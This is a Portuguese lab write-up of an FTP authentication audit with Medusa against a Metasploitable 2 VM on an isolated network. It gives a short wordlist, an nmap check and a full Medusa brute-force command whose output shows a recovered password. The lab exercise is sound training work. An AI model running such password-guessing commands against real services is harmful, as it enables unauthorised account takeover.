# 04 — Preparação da auditoria de autenticação com Medusa

## 1. Objetivo

Preparar o ambiente para avaliar a autenticação FTP utilizando o Medusa, em uma máquina virtual isolada.

## 2. Ferramenta

- Ferramenta: Medusa
- Versão: 2.3
- Módulo: FTP
- Versão do módulo: 2.1
- Servidor de teste: 192.168.56.101
- Porta: 21
- Usuário de laboratório: auditoria

## 3. Lista de senhas

Foi criada uma lista reduzida de senhas fictícias:

Arquivo: `wordlists/ftp-test-passwords.txt`

```text
welcome123
12345678
password
```

A lista é destinada exclusivamente ao ambiente de laboratório.

## 4. Escopo

Os testes estão limitados ao servidor Metasploitable 2, à conta de laboratório `auditoria` e à rede Host-only do VirtualBox.

Nenhuma credencial real ou sistema externo será utilizado.

## 5. Verificação de disponibilidade do serviço

Antes da auditoria de autenticação, foi realizada uma nova verificação com Nmap:

```bash
nmap -p 21 192.168.56.101
```

### Resultado

```text
PORT   STATE SERVICE
21/tcp open  ftp
```

### Análise

O servidor Metasploitable 2 permaneceu acessível na rede isolada, com a porta TCP 21 aberta.

O resultado confirma a disponibilidade do serviço FTP no momento da verificação.

## 6. Execução da auditoria com Medusa

### Objetivo

Avaliar a resistência da autenticação FTP utilizando uma lista reduzida de senhas de teste e uma conta criada exclusivamente para o laboratório.

### Comando executado

```bash
medusa -h 192.168.56.101 -u auditoria -P ~/ftp-security-audit/wordlists/ftp-test-passwords.txt -M ftp -t 1 -f -v 4
```

### Resultado obtido

```text
2026-12-06 15:11:00 ACCOUNT FOUND:
[ftp] Host: 192.168.56.101
User: auditoria
Password: welcome123
[SUCCESS]
```

### Análise

O Medusa identificou uma combinação válida de usuário e senha.

A senha temporária definida para a conta `auditoria` estava presente na lista de testes, permitindo que a ferramenta encontrasse a credencial.

### Evidência

A execução demonstrou que senhas previsíveis ou presentes em listas conhecidas podem comprometer a segurança de contas FTP.

### Conclusão parcial

A auditoria foi concluída com sucesso no ambiente isolado.

O resultado evidencia a importância de utilizar senhas fortes, aplicar políticas de autenticação adequadas e proteger os serviços de transferência de arquivos.